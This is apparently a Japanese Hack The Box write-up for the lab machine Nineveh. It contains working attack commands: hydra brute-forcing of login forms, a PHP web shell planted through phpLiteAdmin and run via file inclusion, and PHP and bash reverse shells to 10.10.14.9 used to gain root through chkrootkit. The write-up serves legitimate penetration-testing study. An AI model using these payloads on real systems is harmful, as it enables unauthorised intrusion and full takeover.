# Nineveh

| | |
|---|---|
| OS | Linux (Ubuntu) |
| Difficulty | Medium |
| 攻略日 | 2022-09-04 |
| 主要テクニック | ログインのブルートフォース / phpLiteAdmin によるPHPコード書き込み + LFI / chkrootkit の cron を悪用した権限昇格 |

> 注記: このページの画像は作成当時 imgur への外部リンクで記録していたため、本リポジトリには含まれていません（リンク切れの可能性あり）。必要なら貼り直します。

## Recon

### nmap

```
$ sudo nmap -sSCV 10.10.10.43
PORT    STATE SERVICE  VERSION
80/tcp  open  http     Apache httpd 2.4.18 ((Ubuntu))
443/tcp open  ssl/http Apache httpd 2.4.18 ((Ubuntu))
| ssl-cert: Subject: commonName=nineveh.htb/organizationName=HackTheBox Ltd/...
```

80と443。SSL証明書から `nineveh.htb` というホスト名が得られる。

### nikto

```
$ nikto -h 10.10.10.43
+ /info.php: Output from the phpinfo() function was found.
```

`/info.php` で phpinfo() が公開されている。

### gobuster

HTTP側:

```
$ gobuster dir -u http://10.10.10.43/ -w raft-medium-directories.txt -x .php,.js,.html
/department  (Status: 301)
/server-status (Status: 403)
```

HTTPS側:

```
$ gobuster dir -k -u https://10.10.10.43/ -w raft-medium-directories.txt -x .php,.js,.html
/db          (Status: 301)
```

HTTPには `/department`、HTTPSには `/db` のログインページがある。

## Foothold

### ログインのブルートフォース

**HTTP `/department`**: 存在しないユーザーは "invalid username"、`admin` だと "Invalid Password!" とエラーが変わる。ユーザー名列挙ができるので `admin` が存在すると判断。

> 補足: エラーがユーザーの有無で変わるのは user enumeration。存在するユーザーを特定してからパスワードだけ総当たりできる。

```
$ hydra -f -l admin -P rockyou.txt 10.10.10.43 http-post-form \
  '/department/login.php:username=^USER^&password=^PASS^:Invalid Password!'
[80][http-post-form] login: admin  password: <REDACTED>
```

**HTTPS `/db`** (phpLiteAdmin) も同様に hydra で突破。

```
$ hydra -f -l admin -P rockyou.txt -s 443 10.10.10.43 https-post-form \
  '/db/index.php:password=^PASS^&remember=yes&login=Log+In&proc_login=true:Incorrect password.'
[443][http-post-form] login: admin  password: <REDACTED>
```

### phpLiteAdmin + LFI による RCE

`/db` は phpLiteAdmin 1.9.3。PoC (exploit-db) の手順どおり、新規DB・テーブルを作成し、フィールドのデフォルト値にPHPを仕込む。

```php
<?php system($_GET['cmd']); ?>
```

作成したDBファイルは `/var/tmp/ninevehNotes.txt.php` として配置される。HTTP側 `/department` の `manage.php?notes=` が LFI になっているため、ここで書き込んだPHPファイルを読み込ませて実行する。

```
http://10.10.10.43/department/manage.php?notes=/var/tmp/ninevehNotes.txt.php&cmd=ls
```

`cmd` パラメータの結果が返り、RCE成立。

> 補足: phpLiteAdmin はDBを `.php` で生成でき、中身に書いたPHPがファイル読み込み時に実行される。LFIと組み合わせてRCEに持ち込む。

### リバースシェル

PHPが使えるので、PHPワンライナーでリバースシェルを取得。

```
php -r '$sock=fsockopen("10.10.14.9",12345);system("/bin/bash <&3 >&3 2>&3");'
```

```
$ sudo rlwrap nc -nlvp 12345
whoami
www-data
```

## Privilege Escalation

`www-data` でシェル取得後、`/tmp` に linpeas と pspy をアップロードして調査。pspy の結果が重要。

```
CMD: UID=0  | /bin/sh /usr/bin/chkrootkit
```

root権限で `chkrootkit` が定期実行されている。

```
$ searchsploit chkrootkit
Chkrootkit 0.49 - Local Privilege Escalation  | linux/local/33899.txt
```

PoC (33899) の手順:

1. `/tmp/update` という名前の実行ファイルを置く（中身はリバースシェル）
2. chkrootkit が root で実行されると `/tmp/update` を root 権限で実行してしまう

```bash
# /tmp/update
#!/bin/bash
/bin/bash -i >& /dev/tcp/10.10.14.9/12345 0>&1
```

nc で待ち受けると、定期実行のタイミングで root シェルが降ってくる。

```
id
uid=0(root) gid=0(root) groups=0(root)
```

> 補足: chkrootkit 0.49以前は `/tmp/update` を実行してしまう。root の cron を pspy で見つけたら、呼ばれる外部ファイルを書けないか確認する。

user flag: `<REDACTED>`
root flag: `<REDACTED>`

## Lessons Learned

- ログインページのエラーメッセージの差異（user enumeration）は、ブルートフォースの前提条件として常に確認する。
- 管理ツール（phpLiteAdmin等）単体で詰まっても、LFI など別の脆弱性と組み合わせることでRCEに到達できる。「コード書き込み」と「コード実行」は別々の脆弱性でよい。
- 権限昇格は pspy での cron/プロセス監視が強力。root が実行するスクリプトが参照する外部ファイルは最優先の攻撃対象。
